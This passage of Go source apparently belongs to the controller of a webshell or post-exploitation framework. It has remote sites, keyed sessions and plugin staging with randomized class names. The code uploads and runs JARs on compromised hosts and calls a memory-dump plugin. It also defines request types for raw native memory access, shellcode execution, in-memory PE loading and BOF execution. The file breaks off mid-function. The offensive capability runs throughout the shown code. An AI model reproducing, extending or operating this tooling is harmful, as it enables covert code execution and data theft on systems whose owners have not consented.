package app

import (
	"archive/zip"
	"bytes"
	"context"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"maps"
	"math"
	"slices"
	"strconv"
	"strings"
	"time"
	"unicode/utf8"

	"noone/internal/assets"
	"noone/internal/comm/envelope"
	"noone/internal/comm/ntlv"
	"noone/internal/comm/session"
	"noone/internal/javaclass"
	"noone/internal/javaexec"
	"noone/internal/javainspector"
	"noone/internal/store"
)

// ==================== Input & Output DTOs ====================

type JavaJARLoadInput struct {
	Action      string               `json:"action,omitempty"` // load_disk | load_memory | assemble_begin | assemble_append | assemble_commit | assemble_abort
	Path        string               `json:"path,omitempty"`
	JarBytesB64 string               `json:"jar_bytes_b64,omitempty"`
	ArtifactID  string               `json:"artifact_id,omitempty"`
	Label       string               `json:"label,omitempty"`
	Parent      *javaexec.ParentSpec `json:"parent,omitempty"`
	UploadID    string               `json:"upload_id,omitempty"`
	TotalBytes  int                  `json:"total_bytes,omitempty"`
	SHA256      string               `json:"sha256,omitempty"`
	ChunkB64    string               `json:"chunk_b64,omitempty"`
	TimeoutMS   uint32               `json:"timeout_ms,omitempty"`
}

type JavaJARInspectInput struct {
	Action           string `json:"action,omitempty"` // list_jars | list_classes | describe
	JarID            string `json:"jar_id,omitempty"`
	Offset           int    `json:"offset,omitempty"`
	Limit            int    `json:"limit,omitempty"`
	Query            string `json:"query,omitempty"`
	IncludeResources bool   `json:"include_resources,omitempty"`
	ClassName        string `json:"class_name,omitempty"`
	ResourceName     string `json:"resource_name,omitempty"`
}

type JavaJARInvokeInput struct {
	Action     string   `json:"action,omitempty"` // invoke | run_main
	JarID      string   `json:"jar_id"`
	ClassName  string   `json:"class_name,omitempty"`
	Method     string   `json:"method,omitempty"`
	Args       string   `json:"args,omitempty"`
	InvokeArgs []string `json:"invoke_args,omitempty"`
	TimeoutMS  uint32   `json:"timeout_ms,omitempty"`
}

type JavaJARUnloadInput struct {
	JarID string `json:"jar_id"`
	Force bool   `json:"force,omitempty"`
}

type JavaJNARuntimeInput struct {
	Action         string         `json:"action,omitempty"` // status | install | uninstall | bridge_has | bridge_describe | bridge_acquire | bridge_invoke | bridge_release | bridge_status
	StagingPath    string         `json:"staging_path,omitempty"`
	Force          bool           `json:"force,omitempty"`
	MemoryLoadMode string         `json:"memory_load_mode,omitempty"`
	ToolID         string         `json:"tool_id,omitempty"`
	ConsumerID     string         `json:"consumer_id,omitempty"`
	LeaseID        string         `json:"lease_id,omitempty"`
	ToolAction     string         `json:"tool_action,omitempty"`
	CallArgs       map[string]any `json:"call_args,omitempty"`
}

type JavaJNAArgSpec struct {
	Type  string `json:"type"`
	Value any    `json:"value,omitempty"`
	Size  int64  `json:"size,omitempty"`
	Wide  bool   `json:"wide,omitempty"`
}

type JavaJNAOutParam struct {
	Index       int    `json:"index"`
	Type        string `json:"type"`
	Size        int64  `json:"size"`
	Value       string `json:"value,omitempty"`
	BytesBase64 string `json:"bytes_base64,omitempty"`
	Hex         string `json:"hex,omitempty"`
	UTF8Preview string `json:"utf8_preview,omitempty"`
}

type JavaJNACallOnceData struct {
	OK            bool              `json:"ok"`
	Library       string            `json:"library"`
	Symbol        string            `json:"symbol"`
	ReturnType    string            `json:"return_type"`
	ReturnValue   any               `json:"return_value"`
	ReturnHex     string            `json:"return_hex,omitempty"`
	LastError     *int              `json:"last_error,omitempty"`
	AutoInstalled bool              `json:"auto_installed,omitempty"`
	OutParams     []JavaJNAOutParam `json:"out_params,omitempty"`
}

type JavaJNANativeInput struct {
	Action           string           `json:"action"` // call_once | load_library | get_function | invoke | alloc | alloc_string | read_memory | write_memory | read_string | write_string | free | release_library | list_handles
	Library          string           `json:"library,omitempty"`
	LibID            string           `json:"lib_id,omitempty"`
	Symbol           string           `json:"symbol,omitempty"`
	CallFlags        int              `json:"call_flags,omitempty"`
	FnID             string           `json:"fn_id,omitempty"`
	ReturnType       string           `json:"return_type,omitempty"`
	ReturnLength     int              `json:"return_length,omitempty"`
	NativeArgs       []JavaJNAArgSpec `json:"args,omitempty"`
	CaptureLastError bool             `json:"capture_last_error,omitempty"`
	AutoInstall      *bool            `json:"auto_install,omitempty"`
	StagingPath      string           `json:"staging_path,omitempty"`
	Size             int64            `json:"size,omitempty"`
	Wide             bool             `json:"wide,omitempty"`
	Value            string           `json:"value,omitempty"`
	HandleID         string           `json:"handle_id,omitempty"`
	MemID            string           `json:"mem_id,omitempty"`
	StrID            string           `json:"str_id,omitempty"`
	Address          string           `json:"address,omitempty"`
	Offset           int64            `json:"offset,omitempty"`
	Length           int              `json:"length,omitempty"`
	DataB64          string           `json:"data_b64,omitempty"`
	Hex              string           `json:"hex,omitempty"`
}

type JavaNativeProbeInput struct {
	StagingPath    string `json:"staging_path,omitempty"`
	VerifyHelper   bool   `json:"verify_helper,omitempty"`
	MemoryLoadMode string `json:"memory_load_mode,omitempty"`
}

type JavaNativeShellcodeInput struct {
	PayloadB64       string `json:"payload_b64,omitempty"`
	PayloadHex       string `json:"payload_hex,omitempty"`
	PayloadPath      string `json:"payload_path,omitempty"`
	DeclaredOS       string `json:"declared_os"`
	DeclaredArch     string `json:"declared_arch"`
	DeclaredBits     string `json:"declared_bits"`
	EntryOffset      int    `json:"entry_offset,omitempty"`
	ArgText          string `json:"arg_text,omitempty"`
	ExecutionMode    string `json:"execution_mode,omitempty"` // helper | in_process
	ConfirmInProcess bool   `json:"confirm_in_process,omitempty"`
	MemoryLoadMode   string `json:"memory_load_mode,omitempty"`
	StagingPath      string `json:"staging_path,omitempty"`
	TimeoutMS        uint32 `json:"timeout_ms,omitempty"`
}

type JavaNativePEInput struct {
	PayloadB64     string `json:"payload_b64,omitempty"`
	PayloadHex     string `json:"payload_hex,omitempty"`
	PayloadPath    string `json:"payload_path,omitempty"`
	ExportName     string `json:"export_name,omitempty"`
	ArgText        string `json:"arg_text,omitempty"`
	MemoryLoadMode string `json:"memory_load_mode,omitempty"`
	StagingPath    string `json:"staging_path,omitempty"`
	TimeoutMS      uint32 `json:"timeout_ms,omitempty"`
}

type JavaNativeBOFInput struct {
	BOFBytesB64    string            `json:"bof_bytes_b64,omitempty"`
	BOFBytesHex    string            `json:"bof_bytes_hex,omitempty"`
	BOFPath        string            `json:"bof_path,omitempty"`
	BOFEntry       string            `json:"bof_entry,omitempty"`
	Args           []javaexec.BOFArg `json:"args,omitempty"`
	BOFArgsB64     string            `json:"bof_args_b64,omitempty"`
	MemoryLoadMode string            `json:"memory_load_mode,omitempty"`
	StagingPath    string            `json:"staging_path,omitempty"`
	TimeoutMS      uint32            `json:"timeout_ms,omitempty"`
}

// ==================== Host & Layer Staging Helpers ====================

var resolveCodeExecLayerOverride func(layerID string) ([]byte, error)

func (s *Service) resolveCodeExecLayerPayload(site *store.Site, keys envelope.DerivedKeys, layerID string) ([]byte, error) {
	kh := hex.EncodeToString(keys.Magic[:])
	s.mu.Lock()
	if cur := s.pluginClients[site.ID]; cur != nil && cur.keyHash == kh && cur.ep == site.Endpoint {
		if cached, ok := cur.javaPayloads[layerID]; ok && cached.variantID == "java5-universal" && len(cached.payload) > 0 {
			out := append([]byte(nil), cached.payload...)
			s.mu.Unlock()
			return out, nil
		}
	}
	s.mu.Unlock()

	var raw []byte
	var err error
	if resolveCodeExecLayerOverride != nil {
		raw, err = resolveCodeExecLayerOverride(layerID)
	}
	if len(raw) == 0 && err == nil {
		raw, err = assets.ResolveCodeExecLayer(layerID)
	}
	if err != nil {
		return nil, err
	}
	renamed, _, err := javaclass.RandomizeClassName(raw, "Plugin")
	if err != nil {
		return nil, fmt.Errorf("randomize code exec layer %s: %w", layerID, err)
	}
	s.mu.Lock()
	cur := s.ensureCachedPluginClientLocked(site, kh)
	cur.javaPayloads[layerID] = cachedPluginPayload{
		variantID: "java5-universal",
		payload:   append([]byte(nil), renamed...),
	}
	s.mu.Unlock()
	return renamed, nil
}

func (s *Service) ensureCachedPluginClientLocked(site *store.Site, kh string) *cachedPluginClient {
	cur := s.pluginClients[site.ID]
	if cur == nil || cur.keyHash != kh || cur.ep != site.Endpoint {
		if cur != nil {
			closeAndClearPendingJarUploadsLocked(cur)
		}
		cur = &cachedPluginClient{
			keyHash:           kh,
			ep:                site.Endpoint,
			javaPayloads:      make(map[string]cachedPluginPayload),
			stagedHostLayers:  make(map[string]string),
			loadedJarBytes:    make(map[string][]byte),
			loadedJarSHA:      make(map[string]string),
			loadedJarDiskPath: make(map[string]string),
			loadedJarMeta:     make(map[string]*loadedJarMeta),
			pendingJarUploads: make(map[string]*pendingJarUploadSession),
		}
		s.pluginClients[site.ID] = cur
	}
	if cur.javaPayloads == nil {
		cur.javaPayloads = make(map[string]cachedPluginPayload)
	}
	if cur.stagedHostLayers == nil {
		cur.stagedHostLayers = make(map[string]string)
	}
	if cur.loadedJarBytes == nil {
		cur.loadedJarBytes = make(map[string][]byte)
	}
	if cur.loadedJarSHA == nil {
		cur.loadedJarSHA = make(map[string]string)
	}
	if cur.loadedJarDiskPath == nil {
		cur.loadedJarDiskPath = make(map[string]string)
	}
	if cur.loadedJarMeta == nil {
		cur.loadedJarMeta = make(map[string]*loadedJarMeta)
	}
	if cur.pendingJarUploads == nil {
		cur.pendingJarUploads = make(map[string]*pendingJarUploadSession)
	}
	return cur
}

func prunePendingJarUploadsLocked(cur *cachedPluginClient, now time.Time) {
	if cur == nil || len(cur.pendingJarUploads) == 0 {
		return
	}
	for uid, sess := range cur.pendingJarUploads {
		if sess == nil || sess.closed || !now.Before(sess.expiresAt) {
			if sess != nil {
				sess.closed = true
			}
			delete(cur.pendingJarUploads, uid)
		}
	}
}

func closeAndClearPendingJarUploadsLocked(cur *cachedPluginClient) {
	if cur == nil || len(cur.pendingJarUploads) == 0 {
		return
	}
	for _, sess := range cur.pendingJarUploads {
		if sess != nil {
			sess.closed = true
		}
	}
	clear(cur.pendingJarUploads)
}

func (s *Service) pruneSitePendingJarUploads(siteID string, now time.Time) {
	if siteID == "" {
		return
	}
	s.mu.Lock()
	if cur := s.pluginClients[siteID]; cur != nil {
		prunePendingJarUploadsLocked(cur, now)
	}
	s.mu.Unlock()
}

func allowedRootsFromScope(authScope *store.ActivityAuthScope) []string {
	if authScope == nil || len(authScope.AllowedRoots) == 0 {
		return nil
	}
	return authScope.AllowedRoots
}

func applyAllowedRootsArg(args map[string]any, allowedRoots []string) {
	if len(allowedRoots) > 0 && args != nil {
		args["allowed_roots"] = []byte(strings.Join(allowedRoots, "\n"))
	}
}

func decisionForJavaExecCode(errCode string) string {
	if errCode == "path_not_allowed" {
		return "deny"
	}
	return "allow"
}

func decodeJARUploadChunk(chunkB64 string) ([]byte, error) {
	var b strings.Builder
	b.Grow(len(chunkB64))
	for i := 0; i < len(chunkB64); i++ {
		switch chunkB64[i] {
		case ' ', '\t', '\r', '\n':
		default:
			b.WriteByte(chunkB64[i])
		}
	}
	clean := b.String()
	if clean == "" {
		return nil, &javaexec.Error{Code: "invalid_input", Message: "chunk_b64 must not be empty"}
	}
	raw, err := base64.StdEncoding.DecodeString(clean)
	if err != nil {
		return nil, &javaexec.Error{Code: "invalid_input", Message: "invalid base64 chunk_b64: " + err.Error()}
	}
	if len(raw) == 0 {
		return nil, &javaexec.Error{Code: "invalid_input", Message: "decoded chunk_b64 is empty"}
	}
	if len(raw) > javaexec.JARChunkBytes {
		return nil, &javaexec.Error{
			Code:    "payload_too_large",
			Message: fmt.Sprintf("chunk size %d exceeds limit of %d bytes", len(raw), javaexec.JARChunkBytes),
		}
	}
	return raw, nil
}

func isValidOptionalSHA256Hex(raw string) bool {
	trimmed := strings.TrimSpace(raw)
	if trimmed == "" {
		return true
	}
	if len(trimmed) != 64 {
		return false
	}
	_, err := hex.DecodeString(trimmed)
	return err == nil
}

func (s *Service) invokeJavaExecHost(
	ctx context.Context,
	site *store.Site,
	keys envelope.DerivedKeys,
	pc session.EndpointSession,
	args map[string]any,
	timeoutMS uint32,
) (*session.PluginExecResponse, error) {
	hostPayload, err := s.resolveCodeExecLayerPayload(site, keys, assets.PluginIDJavaCodeExecHost)
	if err != nil {
		return nil, err
	}
	if timeoutMS == 0 {
		timeoutMS = javaexec.DefaultBytecodeTimeoutMS
	}
	resp, err := pc.InvokePlugin(ctx, session.PluginExecRequest{
		PluginID:  assets.PluginIDJavaCodeExecHost,
		PluginVer: "1.0.0",
		Payload:   hostPayload,
		Args:      args,
		TimeoutMS: timeoutMS,
	})
	if err != nil {
		return nil, err
	}
	kh := hex.EncodeToString(keys.Magic[:])
	if hid := strings.TrimSpace(ntlv.ScalarString(resp.Data["host_id"])); hid != "" {
		s.mu.Lock()
		cur := s.ensureCachedPluginClientLocked(site, kh)
		if cur.codeExecHostID != "" && cur.codeExecHostID != hid {
			clear(cur.stagedHostLayers)
			clear(cur.loadedJarBytes)
			clear(cur.loadedJarSHA)
			clear(cur.loadedJarDiskPath)
			clear(cur.loadedJarMeta)
			closeAndClearPendingJarUploadsLocked(cur)
		}
		cur.codeExecHostID = hid
		s.mu.Unlock()
	}
	if resp.OK && strings.EqualFold(strings.TrimSpace(ntlv.ScalarString(args["action"])), "probe") {
		probeMap := ntlvStringMap(resp.Data)
		if probeMap["ok"] != "0" {
			s.mu.Lock()
			_ = s.ensureCachedPluginClientLocked(site, kh)
			s.mu.Unlock()
			s.rememberSiteProbedJakarta(site.ID, probeMap)
		}
	}
	return resp, nil
}

func (s *Service) invokeJavaExecHostLayer(
	ctx context.Context,
	site *store.Site,
	keys envelope.DerivedKeys,
	pc session.EndpointSession,
	layerID, layerVer string,
	layerArgs map[string]any,
	timeoutMS uint32,
) (*session.PluginExecResponse, error) {
	var layerPayload []byte
	var err error
	switch {
	case layerID == assets.PluginIDBytecodeLoader:
		layerPayload, _, _, _, err = s.resolveBuiltinPluginArtifact(ctx, site, keys, pc, assets.PluginIDBytecodeLoader)
	case layerID == assets.PluginIDMemoryDump:
		layerPayload, _, _, _, err = s.resolveBuiltinPluginArtifact(ctx, site, keys, pc, assets.PluginIDMemoryDump)
	case javainspector.IsInternalPluginID(layerID):
		layerPayload, _, err = s.resolveJavaInspectorLayerPayload(site, keys, layerID)
	default:
		layerPayload, err = s.resolveCodeExecLayerPayload(site, keys, layerID)
	}
	if err != nil {
		return nil, err
	}
	layerSHA := javaexec.SHA256Hex(layerPayload)
	layerSHABytes, _ := hex.DecodeString(layerSHA)

	kh := hex.EncodeToString(keys.Magic[:])
	s.mu.Lock()
	var alreadyStaged bool
	if cur := s.pluginClients[site.ID]; cur != nil && cur.keyHash == kh && cur.ep == site.Endpoint && cur.codeExecHostID != "" {
		alreadyStaged = cur.stagedHostLayers[layerID] == layerSHA
	}
	s.mu.Unlock()

	callArgs := map[string]any{
		"action":     []byte("layer_exec"),
		"layer_id":   []byte(layerID),
		"layer_ver":  []byte(layerVer),
		"layer_args": layerArgs,
	}
	if !alreadyStaged {
		callArgs["layer_payload"] = layerPayload
		callArgs["layer_sha256"] = layerSHABytes
	}
	resp, err := s.invokeJavaExecHost(ctx, site, keys, pc, callArgs, timeoutMS)
	if err != nil {
		return nil, err
	}
	if ntlv.ScalarString(resp.Data["error_code"]) == "layer_not_staged" && alreadyStaged {
		callArgs["layer_payload"] = layerPayload
		callArgs["layer_sha256"] = layerSHABytes
		resp, err = s.invokeJavaExecHost(ctx, site, keys, pc, callArgs, timeoutMS)
		if err != nil {
			return nil, err
		}
	}
	errCode := strings.TrimSpace(ntlv.ScalarString(resp.Data["error_code"]))
	if resp.OK &&
		errCode != "layer_not_staged" &&
		errCode != "payload_too_large" &&
		errCode != "digest_mismatch" &&
		errCode != "abi_mismatch" {
		s.mu.Lock()
		cur := s.ensureCachedPluginClientLocked(site, kh)
		cur.stagedHostLayers[layerID] = layerSHA
		s.mu.Unlock()
	}
	return resp, nil
}

func (s *Service) notifyJavaExecConsumerUnloaded(ctx context.Context, site *store.Site, keys envelope.DerivedKeys, pc session.EndpointSession, consumerID string) {
	if site == nil || consumerID == "" || consumerID == "*" {
		return
	}
	_, _ = s.invokeJavaExecHost(ctx, site, keys, pc, map[string]any{
		"action":     []byte("tools_bridge"),
		"sub_action": []byte("consumer_unloaded"),
		"sub_args": map[string]any{
			"consumer_id": []byte(consumerID),
		},
	}, 5000)
}

func (s *Service) uploadChunkedToHost(
	ctx context.Context,
	site *store.Site,
	keys envelope.DerivedKeys,
	pc session.EndpointSession,
	purpose string,
	data []byte,
	timeoutMS uint32,
) (string, error) {
	sha := javaexec.SHA256Hex(data)
	beginResp, err := s.invokeJavaExecHost(ctx, site, keys, pc, map[string]any{
		"action":      []byte("assemble_begin"),
		"purpose":     []byte(purpose),
		"total_bytes": []byte(strconv.Itoa(len(data))),
		"sha256":      []byte(sha),
	}, max(timeoutMS, 15000))
	if err != nil {
		return "", err
	}
	bm := ntlvStringMap(beginResp.Data)
	if !beginResp.OK || bm["ok"] == "0" {
		return "", &javaexec.Error{Code: firstNonEmpty(bm["error_code"], "upload_failed"), Message: firstNonEmpty(bm["error_message"], "assemble_begin failed")}
	}
	uploadID := bm["upload_id"]
	if uploadID == "" {
		return "", &javaexec.Error{Code: "upload_failed", Message: "missing upload_id from host assemble_begin"}
	}
	for off := 0; off < len(data); off += javaexec.JARChunkBytes {
		end := min(off+javaexec.JARChunkBytes, len(data))
		chunkResp, cerr := s.invokeJavaExecHost(ctx, site, keys, pc, map[string]any{
			"action":    []byte("assemble_append"),
			"upload_id": []byte(uploadID),
			"chunk":     data[off:end],
		}, max(timeoutMS, 15000))
		if cerr != nil {
			s.abortHostUpload(ctx, site, keys, pc, uploadID)
			return "", cerr
		}
		cm := ntlvStringMap(chunkResp.Data)
		if !chunkResp.OK || cm["ok"] == "0" {
			s.abortHostUpload(ctx, site, keys, pc, uploadID)
			return "", &javaexec.Error{Code: firstNonEmpty(cm["error_code"], "upload_failed"), Message: firstNonEmpty(cm["error_message"], "assemble_append failed")}
		}
	}
	return uploadID, nil
}

func (s *Service) abortHostUpload(ctx context.Context, site *store.Site, keys envelope.DerivedKeys, pc session.EndpointSession, uploadID string) {
	if uploadID == "" {
		return
	}
	_, _ = s.invokeJavaExecHost(ctx, site, keys, pc, map[string]any{
		"action":    []byte("assemble_abort"),
		"upload_id": []byte(uploadID),
	}, 5000)
}

func (s *Service) buildInMemoryJARFromArtifact(siteID, artifactID string) ([]byte, string, error) {
	art, ok := s.lookupJavaExecArtifact(siteID, artifactID)
	if !ok {
		return nil, "", &javaexec.Error{Code: "not_found", Message: "compiled artifact not found or expired: " + artifactID}
	}
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	manifest := "Manifest-Version: 1.0\r\nCreated-By: 17.0 (Eclipse Compiler)\r\n"
	if art.PrimaryClassName != "" {
		manifest += "Main-Class: " + art.PrimaryClassName + "\r\n"
	}
	mw, err := zw.Create("META-INF/MANIFEST.MF")
	if err != nil {
		return nil, "", err
	}
	if _, err := mw.Write([]byte(manifest)); err != nil {
		return nil, "", err
	}
	for _, cls := range art.Classes {
		raw, err := base64.StdEncoding.DecodeString(cls.ClassBytesB64)
		if err != nil {
			return nil, "", err
		}
		entry := strings.ReplaceAll(cls.ClassName, ".", "/") + ".class"
		cw, err := zw.Create(entry)
		if err != nil {
			return nil, "", err
		}
		if _, err := cw.Write(raw); err != nil {
			return nil, "", err
		}
	}
	if err := zw.Close(); err != nil {
		return nil, "", err
	}
	label := art.PrimaryClassName
	if idx := strings.LastIndexByte(label, '.'); idx >= 0 {
		label = label[idx+1:]
	}
	if label == "" {
		label = "snippet"
	}
	return buf.Bytes(), label + ".jar", nil
}

func (s *Service) lookupLoadedJarBytes(siteID, jarID string) ([]byte, string) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if cur := s.pluginClients[siteID]; cur != nil {
		if b := cur.loadedJarBytes[jarID]; len(b) > 0 {
			return append([]byte(nil), b...), cur.loadedJarSHA[jarID]
		}
	}
	return nil, ""
}

func (s *Service) lookupLoadedJarSHA(siteID, jarID string) string {
	s.mu.Lock()
	defer s.mu.Unlock()
	if cur := s.pluginClients[siteID]; cur != nil {
		return cur.loadedJarSHA[jarID]
	}
	return ""
}

const (
	memoryJarSentinelPath = ":memory:"
	maxJarParentWalkDepth = 16
)

type hostJarGraphEntry struct {
	jarID        string
	mode         string
	path         string
	sha256       string
	parentJarIDs []string
}

func parseJarParentIDsFromMap(entry map[string]any) []string {
	var list []string
	switch raw := entry["parent_jar_ids"].(type) {
	case []any:
		for _, item := range raw {
			if s := strings.TrimSpace(ntlv.ScalarString(item)); s != "" {
				list = append(list, s)
			}
		}
	case []string:
		list = append(list, raw...)
	default:
		if s := strings.TrimSpace(ntlv.ScalarString(raw)); s != "" {
			list = append(list, s)
		}
	}
	return javaexec.SplitJarIDRefs(ntlv.ScalarString(entry["parent_jar_id"]), list)
}

func (s *Service) rememberLoadedJarMeta(site *store.Site, keys envelope.DerivedKeys, jarID, sha, diskPath string, parentJarIDs []string) {
	if jarID == "" {
		return
	}
	normSHA := strings.ToLower(strings.TrimSpace(sha))
	parents := javaexec.SplitJarIDRefs("", parentJarIDs)
	kh := hex.EncodeToString(keys.Magic[:])
	s.mu.Lock()
	cur := s.ensureCachedPluginClientLocked(site, kh)
	if normSHA != "" {
		cur.loadedJarSHA[jarID] = normSHA
	}
	if diskPath != "" {
		cur.loadedJarDiskPath[jarID] = diskPath
	}
	meta := cur.loadedJarMeta[jarID]
	if meta == nil {
		meta = &loadedJarMeta{}
		cur.loadedJarMeta[jarID] = meta
	}
	if normSHA != "" {
		meta.sha256 = normSHA
	}
	if diskPath != "" {
		meta.diskPath = diskPath
	}
	meta.parentJarIDs = parents
	s.mu.Unlock()
}

func (s *Service) rememberLoadedJarBytes(site *store.Site, keys envelope.DerivedKeys, jarID string, raw []byte, sha string) {
	s.rememberLoadedJarBytesWithSource(site, keys, jarID, raw, sha, "", nil)
}

func (s *Service) rememberLoadedJarBytesWithSource(site *store.Site, keys envelope.DerivedKeys, jarID string, raw []byte, sha, sourcePath string, parentJarIDs []string) {
	if jarID == "" || len(raw) == 0 || len(raw) > javaexec.MaxJARMemoryBytes {
		return
	}
	kh := hex.EncodeToString(keys.Magic[:])
	s.mu.Lock()
	cur := s.ensureCachedPluginClientLocked(site, kh)
	cur.loadedJarBytes[jarID] = append([]byte(nil), raw...)
	if sha == "" {
		sha = javaexec.SHA256Hex(raw)
	}
	normSHA := strings.ToLower(strings.TrimSpace(sha))
	cur.loadedJarSHA[jarID] = normSHA
	if sourcePath != "" {
		cur.loadedJarDiskPath[jarID] = sourcePath
	}
	meta := cur.loadedJarMeta[jarID]
	if meta == nil && (sourcePath != "" || parentJarIDs != nil) {
		meta = &loadedJarMeta{}
		cur.loadedJarMeta[jarID] = meta
	}
	if meta != nil {
		meta.sha256 = normSHA
		if sourcePath != "" {
			meta.diskPath = sourcePath
		}
		if parentJarIDs != nil {
			meta.parentJarIDs = javaexec.SplitJarIDRefs("", parentJarIDs)
		}
	}
	s.mu.Unlock()
}

func (s *Service) forgetLoadedJarBytes(siteID, jarID string) {
	s.mu.Lock()
	if cur := s.pluginClients[siteID]; cur != nil {
		delete(cur.loadedJarBytes, jarID)
		delete(cur.loadedJarSHA, jarID)
		delete(cur.loadedJarDiskPath, jarID)
		delete(cur.loadedJarMeta, jarID)
	}
	s.mu.Unlock()
}

func (s *Service) checkCachedDiskJarAllowedRoots(siteID, jarID string, allowedRoots []string) error {
	if len(allowedRoots) == 0 || siteID == "" || strings.TrimSpace(jarID) == "" {
		return nil
	}
	s.mu.Lock()
	defer s.mu.Unlock()
	cur := s.pluginClients[siteID]
	if cur == nil {
		return nil
	}
	visited := make(map[string]bool)
	var walk func(id string, depth int) error
	walk = func(id string, depth int) error {
		id = strings.TrimSpace(id)
		if id == "" || visited[id] {
			return nil
		}
		if depth > maxJarParentWalkDepth {
			return &javaexec.Error{Code: "path_not_allowed", Message: "path outside allowed_roots: parent JAR chain depth exceeds limit"}
		}
		visited[id] = true
		diskPath := cur.loadedJarDiskPath[id]
		meta := cur.loadedJarMeta[id]
		if diskPath == "" && meta != nil {
			diskPath = meta.diskPath
		}
		if diskPath != "" && diskPath != memoryJarSentinelPath {
			if err := javaexec.CheckAllowedRoots(diskPath, allowedRoots); err != nil {
				return err
			}
		}
		if meta != nil {
			for _, pid := range meta.parentJarIDs {
				if err := walk(pid, depth+1); err != nil {
					return err
				}
			}
		}
		return nil
	}
	return walk(jarID, 0)
}

func (s *Service) isKnownAllowedJarHandle(siteID, jarID string, allowedRoots []string) bool {
	if len(allowedRoots) == 0 {
		return true
	}
	if siteID == "" || strings.TrimSpace(jarID) == "" {
		return false
	}
	s.mu.Lock()
	defer s.mu.Unlock()
	cur := s.pluginClients[siteID]
	if cur == nil {
		return false
	}
	visited := make(map[string]bool)
	var walk func(id string, depth int) bool
	walk = func(id string, depth int) bool {
		id = strings.TrimSpace(id)
		if id == "" {
			return false
		}
		if visited[id] {
			return true
		}
		if depth > maxJarParentWalkDepth {
			return false
		}
		visited[id] = true
		meta := cur.loadedJarMeta[id]
		if meta == nil {
			return false
		}
		diskPath := cur.loadedJarDiskPath[id]
		if diskPath == "" {
			diskPath = meta.diskPath
		}
		if diskPath == "" {
			return false
		}
		if diskPath != memoryJarSentinelPath {
			if err := javaexec.CheckAllowedRoots(diskPath, allowedRoots); err != nil {
				return false
			}
		}
		for _, pid := range meta.parentJarIDs {
			if !walk(pid, depth+1) {
				return false
			}
		}
		return true
	}
	return walk(jarID, 0)
}

func (s *Service) refreshLoadedJarGraphFromList(site *store.Site, keys envelope.DerivedKeys, rawList []any) map[string]hostJarGraphEntry {
	graph := make(map[string]hostJarGraphEntry, len(rawList))
	for _, item := range rawList {
		entry, ok := item.(map[string]any)
		if !ok {
			continue
		}
		jid := strings.TrimSpace(ntlv.ScalarString(entry["jar_id"]))
		if jid == "" {
			continue
		}
		mode := strings.ToLower(strings.TrimSpace(ntlv.ScalarString(entry["mode"])))
		jarPath := strings.TrimSpace(ntlv.ScalarString(entry["path"]))
		sha := strings.ToLower(strings.TrimSpace(ntlv.ScalarString(entry["sha256"])))
		parentIDs := parseJarParentIDsFromMap(entry)
		graph[jid] = hostJarGraphEntry{
			jarID:        jid,
			mode:         mode,
			path:         jarPath,
			sha256:       sha,
			parentJarIDs: parentIDs,
		}
		sourceMarker := memoryJarSentinelPath
		if mode == "disk" {
			sourceMarker = jarPath
		}
		s.rememberLoadedJarMeta(site, keys, jid, sha, sourceMarker, parentIDs)
	}
	return graph
}

func (s *Service) checkJarGraphAllowedRoots(siteID, jarID string, graph map[string]hostJarGraphEntry, allowedRoots []string) error {
	if len(allowedRoots) == 0 {
		return nil
	}
	visited := make(map[string]bool)
	var walk func(id string, depth int) error
	walk = func(id string, depth int) error {
		id = strings.TrimSpace(id)
		if id == "" || visited[id] {
			return nil
		}
		if depth > maxJarParentWalkDepth {
			return &javaexec.Error{Code: "path_not_allowed", Message: "path outside allowed_roots: parent JAR chain depth exceeds limit"}
		}
		visited[id] = true
		if info, ok := graph[id]; ok {
			if info.mode == "disk" {
				if err := javaexec.CheckAllowedRoots(info.path, allowedRoots); err != nil {
					return err
				}
			}
			for _, pid := range info.parentJarIDs {
				if err := walk(pid, depth+1); err != nil {
					return err
				}
			}
			return nil
		}
		// Fallback to cached metadata for an ancestor handle if it is no longer listed on host.
		var diskPath string
		var parentIDs []string
		var hasMeta bool
		s.mu.Lock()
		if cur := s.pluginClients[siteID]; cur != nil {
			diskPath = cur.loadedJarDiskPath[id]
			if meta := cur.loadedJarMeta[id]; meta != nil {
				hasMeta = true
				if diskPath == "" {
					diskPath = meta.diskPath
				}
				parentIDs = append([]string(nil), meta.parentJarIDs...)
			}
		}
		s.mu.Unlock()
		if diskPath != "" && diskPath != memoryJarSentinelPath {
			if err := javaexec.CheckAllowedRoots(diskPath, allowedRoots); err != nil {
				return err
			}
		} else if !hasMeta && diskPath == "" {
			return &javaexec.Error{Code: "path_not_allowed", Message: "path outside allowed_roots: unable to verify ancestor JAR handle " + id}
		}
		for _, pid := range parentIDs {
			if err := walk(pid, depth+1); err != nil {
				return err
			}
		}
		return nil
	}
	return walk(jarID, 0)
}

func (s *Service) lookupParentJarSHAFromHost(
	ctx context.Context,
	site *store.Site,
	keys envelope.DerivedKeys,
	pc session.EndpointSession,
	jarID string,
	allowedRoots []string,
) (string, error) {
	trimmed := strings.TrimSpace(jarID)
	if trimmed == "" {
		return "", &javaexec.Error{Code: "invalid_argument", Message: "parent.jar_id is required"}
	}
	layerArgs := map[string]any{"action": []byte("list_jars")}
	applyAllowedRootsArg(layerArgs, allowedRoots)
	resp, err := s.invokeJavaExecHostLayer(ctx, site, keys, pc, javaexec.JARHostLayerID, javaexec.JARPluginVer, layerArgs, 15000)
	if err != nil {
		return "", err
	}
	m := ntlvStringMap(resp.Data)
	if !resp.OK || m["ok"] == "0" {
		return "", &javaexec.Error{
			Code:    firstNonEmpty(resp.ErrorCode, m["error_code"], "jar_inspect_failed"),
			Message: firstNonEmpty(resp.ErrorMessage, m["error_message"], "failed to inspect loaded JAR handles"),
		}
	}
	rawList, _ := resp.Data["jars"].([]any)
	graph := s.refreshLoadedJarGraphFromList(site, keys, rawList)
	info, ok := graph[trimmed]
	if !ok {
		return "", &javaexec.Error{Code: "handle_not_found", Message: "JAR handle not found on host: " + trimmed}
	}
	if len(allowedRoots) > 0 {
		if cerr := s.checkJarGraphAllowedRoots(site.ID, trimmed, graph, allowedRoots); cerr != nil {
			return "", cerr
		}
	}
	return info.sha256, nil
}

func (s *Service) resolveParentJarSHAForSite(ctx context.Context, siteID, jarID string, allowedRoots []string) (string, error) {
	call, err := s.newRemotePluginClient(ctx, siteID, s.pingTimeout)
	if err != nil {
		return "", err
	}
	defer call.cancel()
